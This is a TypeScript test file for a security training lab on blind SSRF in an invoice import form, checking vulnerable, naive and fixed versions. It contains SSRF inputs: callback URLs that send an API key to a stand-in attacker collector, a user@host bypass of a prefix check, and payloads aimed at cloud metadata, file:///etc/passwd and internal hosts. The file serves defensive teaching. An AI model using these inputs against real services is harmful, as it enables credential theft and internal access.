import { afterEach, beforeEach, test } from "node:test";
import assert from "node:assert/strict";
import { a10Base, a10SignIn, closeTraceCursors, collectorLog, demoFences, getPage, partnerLog, postForm, resetA10, traceCursor, ORIGINS } from "./helpers.ts";
import type { PageResult } from "./helpers.ts";

// ssrf-blind-callback: the invoice import answers "Thanks" whatever the link is and fetches later with
// Nordvik's Ledgerly API key. Vulnerable fetches any link, so the attacker's collector (the stand-in
// internet's 198.51.100.20) gets a request with the key; Naive's startsWith check falls to user@host;
// Fixed refuses both links at once, nothing reaches the collector, and the real invoice host still gets
// the import with the key.

const ID = "ssrf-blind-callback";
const LESSON = "A10/blind-ssrf/invoice-import.md";
const FILE = "NV-2026-0042.pdf";
type Mode = "vulnerable" | "naive" | "fixed";
const oob = (mode: Mode) => `http://198.51.100.20:8000/oob/${mode}/${FILE}`;
const atLink = (mode: Mode) => `http://invoices.ledgerly.example@198.51.100.20:8000/oob/${mode}/${FILE}`;
const LEDGERLY = `http://invoices.ledgerly.example/nordvik/${FILE}`;
const KEY = "Bearer DEMO-LEDGERLY-API-KEY-NOT-REAL"; // secret-scan:allow
const THANKS = "Thanks. We will import the invoice in a few minutes.";
const NAIVE_REFUSAL = "We import invoices from Ledgerly only.";
const FIXED_REFUSAL = "We import invoices only from invoices.ledgerly.example.";

beforeEach(resetA10);
afterEach(closeTraceCursors);

/** Anna's import of `source` on `mode`'s page. */
async function importLink(mode: Mode, source: string, cookie?: string): Promise<PageResult> {
  const base = a10Base(ID, mode);
  const r = await postForm(`${base}/invoices/import`, { source }, cookie ?? (await a10SignIn(base)));
  assert.equal(r.status, 200, r.text.slice(0, 300));
  return r;
}
const answer = (r: PageResult) => /<p class="(?:notice|alert)" role="(?:status|alert)">([^<]*)<\/p>/.exec(r.text)?.[1] ?? `no answer in: ${r.text.slice(0, 300)}`;

/** The collector's /oob/ lines for `mode`, polled until `want` arrive or `ms` pass. */
async function oobLines(mode: Mode, want: number, ms = 5000): Promise<string[]> {
  const deadline = Date.now() + ms;
  for (;;) {
    const lines = (await collectorLog()).split("\n").filter((l) => l.includes(`/oob/${mode}/`));
    if (lines.length >= want || Date.now() >= deadline) return lines;
    await new Promise((r) => setTimeout(r, 250));
  }
}

/** The collector's callbacks page for `mode`, as the Victim pane loads it (the lesson's attacker-web `loot/oob`). */
async function lootPage(mode: Mode): Promise<string> {
  const r = await getPage(`${ORIGINS.collector}/loot/oob/${mode}`);
  assert.equal(r.status, 200, r.text.slice(0, 300));
  return r.text;
}

/** The page's rows: path, from and the marked Authorization value. */
const lootRows = (page: string) =>
  [...page.matchAll(/<tr><td>[^<]*<\/td><td>GET<\/td><td>([^<]*)<\/td><td>([^<]*)<\/td><td><mark>([^<]*)<\/mark><\/td>/g)].map((m) => ({ path: m[1], from: m[2], auth: m[3] }));

test("the lesson's victim fences are Anna's sign-in, then each part's links and the real invoice", async () => {
  assert.deepEqual(await demoFences(LESSON, "victim"), ["anna.berg", "midsommar-pole-7", oob("vulnerable"), "anna.berg", "midsommar-pole-7", oob("naive"), atLink("naive"), "anna.berg", "midsommar-pole-7", atLink("fixed"), LEDGERLY]);
});

test("vulnerable: the import answers thanks at once, shows nothing of the fetch, and the collector gets the request with the API key", async () => {
  const trace = await traceCursor(ID, "portal", "vulnerable");
  const t0 = Date.now();
  const r = await importLink("vulnerable", oob("vulnerable"));
  assert.equal(answer(r), THANKS);
  assert.ok(Date.now() - t0 < 4000, "the page does not wait for the fetch");
  assert.doesNotMatch(r.text, /198\.51\.100\.10|DEMO-LEDGERLY|→ 200|curl/, "a blind page shows nothing of the fetch");
  const lines = await oobLines("vulnerable", 1);
  assert.equal(lines.length, 1, lines.join("\n"));
  assert.match(lines[0]!, new RegExp(`GET /oob/vulnerable/${FILE} from=198\\.51\\.100\\.10 .*auth=\\[${KEY}\\]`));
  // the presenter's trace shows the outgoing request although the page did not
  const fetchLine = await trace.next((e) => e["mode"] === "vulnerable" && e["kind"] === "fetch", 12_000);
  assert.match(String(fetchLine["detail"]), new RegExp(`^fetch worker → 198\\.51\\.100\\.20:8000 \\(internet\\): curl GET http://198\\.51\\.100\\.20:8000/oob/vulnerable/${FILE} with the Ledgerly API key → 200 `));
  assert.doesNotMatch(String(fetchLine["detail"]), /DEMO-LEDGERLY/, "the key is not in the trace");
});

test("vulnerable: the callbacks page the lesson opens in the Victim pane has the worker's row, its key marked", async () => {
  assert.deepEqual(await demoFences(LESSON), [], "no attacker-terminal fence: the proof is in the Victim pane");
  assert.deepEqual(await demoFences(LESSON, "attacker-web"), ["loot/oob", "loot/oob", "loot/oob"]);
  assert.equal(answer(await importLink("vulnerable", oob("vulnerable"))), THANKS);
  assert.equal((await oobLines("vulnerable", 1)).length, 1);
  const page = await lootPage("vulnerable");
  assert.match(page, /<h1>Callbacks · vulnerable<\/h1><p>1 callback to \/oob\/vulnerable\/ · newest first<\/p>/);
  assert.deepEqual(lootRows(page), [{ path: `/oob/vulnerable/${FILE}`, from: "198.51.100.10", auth: KEY }]);
});

test("naive: the plain link is refused and never arrives; the user@host link starts right and calls out with the key", async () => {
  const base = a10Base(ID, "naive");
  const cookie = await a10SignIn(base);
  assert.equal(answer(await importLink("naive", oob("naive"), cookie)), NAIVE_REFUSAL);
  assert.equal(answer(await importLink("naive", atLink("naive"), cookie)), THANKS);
  const lines = await oobLines("naive", 1);
  assert.equal(lines.length, 1, lines.join("\n"));
  assert.match(lines[0]!, new RegExp(`GET /oob/naive/${FILE} from=198\\.51\\.100\\.10 .*auth=\\[${KEY}\\]`));
  const rows = lootRows(await lootPage("naive"));
  assert.equal(rows.length, 1, "one row: the user@host import; the refused link never arrived");
  assert.deepEqual(rows[0], { path: `/oob/naive/${FILE}`, from: "198.51.100.10", auth: KEY });
});

test("fixed: both links are refused at once with one text, and no fixed marker reaches the collector within 5 s", async () => {
  const base = a10Base(ID, "fixed");
  const cookie = await a10SignIn(base);
  const pages: string[] = [];
  for (const link of [oob("fixed"), atLink("fixed"), "http://198.51.100.20:8000/", "http://10.69.0.20/", "http://169.254.169.254/latest/meta-data/", "file:///etc/passwd", "http://invoices.ledgerly.example.attacker.example/x", "http://invoices.ledgerly.example:8080/x", "not a url"]) {
    const t0 = Date.now();
    const r = await importLink("fixed", link, cookie);
    assert.ok(Date.now() - t0 < 2000, `${link} answered at once`);
    assert.equal(answer(r), FIXED_REFUSAL, link);
    pages.push(r.text);
  }
  assert.equal(new Set(pages).size, 1, "every refusal is the same page");
  assert.doesNotMatch(pages[0]!, /<input[^>]*type="hidden"|198\.51\.100|DEMO-LEDGERLY/);
  assert.deepEqual(await oobLines("fixed", 1, 5000), []);
  const page = await lootPage("fixed");
  assert.match(page, /<p>No callbacks for fixed yet\.<\/p>/, "the lesson's callbacks page for Fixed is empty");
});

test("fixed: Ledgerly receives the import, with the key", async () => {
  const trace = await traceCursor(ID, "portal", "fixed");
  assert.equal(answer(await importLink("fixed", LEDGERLY)), THANKS);
  const line = await trace.next((e) => e["mode"] === "fixed" && e["kind"] === "fetch", 12_000);
  assert.match(String(line["detail"]), /^fetch worker → 198\.51\.100\.80:80 \(internet\): pinned GET http:\/\/invoices\.ledgerly\.example\/nordvik\/NV-2026-0042\.pdf → 200/);
  let imports: Record<string, string>[] = [];
  for (let i = 0; i < 20 && imports.length === 0; i++) {
    imports = await partnerLog("imports");
    if (imports.length === 0) await new Promise((r) => setTimeout(r, 250));
  }
  assert.equal(imports.length, 1, JSON.stringify(imports));
  assert.equal(imports[0]!["path"], `/nordvik/${FILE}`);
  assert.equal(imports[0]!["authorization"], KEY);
});
